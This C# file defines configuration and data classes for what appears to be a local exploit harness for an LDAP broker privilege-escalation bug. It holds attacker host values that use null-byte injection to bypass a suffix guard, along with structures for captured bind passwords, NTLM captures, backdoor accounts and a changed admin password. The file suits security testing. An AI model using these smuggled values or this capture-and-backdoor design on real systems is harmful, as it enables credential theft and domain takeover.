namespace Eop439R3;

public sealed class BrokerConfig
{
    public string AllowedSuffix { get; set; } = ".corp.example";
    public string SvcDn { get; set; } = "CN=svc-ldap,CN=Users,DC=corp,DC=example";
    public string SvcPlainUser { get; set; } = "corp\\svc-ldap";
    public string SvcPassword { get; set; } = "";
    public int LdapPort { get; set; } = 14439;
    public int ListenPort { get; set; } = 14440;
    public string Guard { get; set; } = "suffix";
    public string GuardMode { get; set; } = "suffix";
    public string Auth { get; set; } = "simple";
    public string BaseDn { get; set; } = "CN=Users,DC=corp,DC=example";
    public bool UsePortInPath { get; set; } = true;
    public string LogPath { get; set; } = "";
    public string ReadyPath { get; set; } = "";
}

public sealed class DirectoryConfig
{
    public string SvcUser { get; set; } = "CN=svc-ldap,CN=Users,DC=corp,DC=example";
    public string SvcPassword { get; set; } = "";
    public string TenantSecret { get; set; } = "";
    public string SecretSearchBase { get; set; } = "CN=DirectorySecrets,DC=corp,DC=example";
    public string AdminUserDn { get; set; } = "CN=eop439admin,CN=Users,DC=corp,DC=example";
    public string AdminUserPassword { get; set; } = "";
    public string AdminGroupDn { get; set; } = "CN=DomainAdmins,OU=Groups,DC=corp,DC=example";
    public string PrivilegedGroupDn { get; set; } = "CN=PrivilegedAdmins,OU=Groups,DC=corp,DC=example";
    public string AdminSecret { get; set; } = "";
    public string AdminSecretSearchBase { get; set; } = "CN=AdminSecrets,DC=corp,DC=example";
    public int Port { get; set; } = 1389;
    public int SecurePort { get; set; } = 0;
    public string CertPath { get; set; } = "";
    public string CertPassword { get; set; } = "";
    public string StatePath { get; set; } = "";
    public string LogPath { get; set; } = "";
    public string ReadyPath { get; set; } = "";
}

public sealed class ClientConfig
{
    public string BrokerHost { get; set; } = "127.0.0.1";
    public int BrokerPort { get; set; } = 14440;
    public string AttackerListenIp { get; set; } = "127.0.0.1";
    public string LegitListenIp { get; set; } = "127.0.0.2";
    public int SimpleLdapPort { get; set; } = 14439;
    public int NtlmLdapPort { get; set; } = 14441;
    public int MachineLdapPort { get; set; } = 14443;
    public string AllowedHost { get; set; } = "tenant.corp.example";
    public string AttackHostSimple { get; set; } = "127.0.0.1:14439\u0000tenant.corp.example";
    public string AttackHostNtlm { get; set; } = "127.0.0.1:14441\u0000tenant.corp.example";
    public string AttackHostMachine { get; set; } = "127.0.0.1:14443\u0000tenant.corp.example";
    public int DefaultLdapPort { get; set; } = 389;
    public string AttackHostDefault { get; set; } = "127.0.0.1\u0000tenant.corp.example";
    public string DirectoryHost { get; set; } = "127.0.0.1";
    public int DirectoryPort { get; set; } = 1389;
    public string DirectorySecureHost { get; set; } = "localhost";
    public int DirectorySecurePort { get; set; } = 0;
    public bool UseSecureDirectory { get; set; } = false;
    public string ProtectedBrokerConfig { get; set; } = "";
    public string ProtectedDirectoryConfig { get; set; } = "";
    public string OutLog { get; set; } = "";
    public string StateFile { get; set; } = "";
    public string SecretSearchBase { get; set; } = "CN=DirectorySecrets,DC=corp,DC=example";
    public string AdminSecretSearchBase { get; set; } = "CN=AdminSecrets,DC=corp,DC=example";
    public string UsersBase { get; set; } = "CN=Users,DC=corp,DC=example";
    public string GroupDn { get; set; } = "CN=PrivilegedAdmins,OU=Groups,DC=corp,DC=example";
    public string AdminGroupDn { get; set; } = "CN=DomainAdmins,OU=Groups,DC=corp,DC=example";
    public string AdminUserDn { get; set; } = "CN=eop439admin,CN=Users,DC=corp,DC=example";
    public string UserDn { get; set; } = "CN=svc-ldap,CN=Users,DC=corp,DC=example";
    public string AdldsHost { get; set; } = "127.0.0.1";
    public int AdldsPort { get; set; } = 11389;
    public int AdldsSecurePort { get; set; } = 11636;
    public string AdldsBaseDn { get; set; } = "DC=corp,DC=example";
    public string AdldsSvcDn { get; set; } = "CN=svc-ldap,OU=Users,DC=corp,DC=example";
    public string AdldsUsersOu { get; set; } = "OU=Users,DC=corp,DC=example";
    public string AdldsAdminDn { get; set; } = "CN=eop439admin,OU=Users,DC=corp,DC=example";
    public string AdldsAdminGroupDn { get; set; } = "CN=DomainAdmins,OU=Groups,DC=corp,DC=example";
    public string AdldsPrivGroupDn { get; set; } = "CN=PrivilegedAdmins,OU=Groups,DC=corp,DC=example";
    public string AdldsTenantSecretDn { get; set; } = "CN=DirectorySecrets,DC=corp,DC=example";
    public string AdldsAdminSecretDn { get; set; } = "CN=AdminSecrets,DC=corp,DC=example";
}

public sealed class BrokerRequest
{
    public string Op { get; set; } = "bind";
    public string Host { get; set; } = "";
}

public sealed class BrokerResponse
{
    public bool Ok { get; set; }
    public bool GuardPassed { get; set; }
    public string Stage { get; set; } = "";
    public string Detail { get; set; } = "";
    public string Auth { get; set; } = "";
    public string Guard { get; set; } = "";
}

public sealed class ClientState
{
    public List<string> CapturedUsers { get; set; } = new();
    public List<string> CapturedPasswords { get; set; } = new();
    public List<string> BackdoorDns { get; set; } = new();
    public List<string> BackdoorPasswords { get; set; } = new();
    public string AdminDn { get; set; } = "";
    public string AdminNewPassword { get; set; } = "";
}

public sealed class BindCapture
{
    public string User { get; set; } = "";
    public string Password { get; set; } = "";
    public int Bytes { get; set; }
    public string Hex { get; set; } = "";
    public DateTime Utc { get; set; } = DateTime.UtcNow;
}

public sealed class NtlmCapture
{
    public string User { get; set; } = "";
    public string Domain { get; set; } = "";
    public string Workstation { get; set; } = "";
    public int Bytes { get; set; }
    public string Hex { get; set; } = "";
    public byte[] Raw { get; set; } = Array.Empty<byte>();
    public DateTime Utc { get; set; } = DateTime.UtcNow;
}
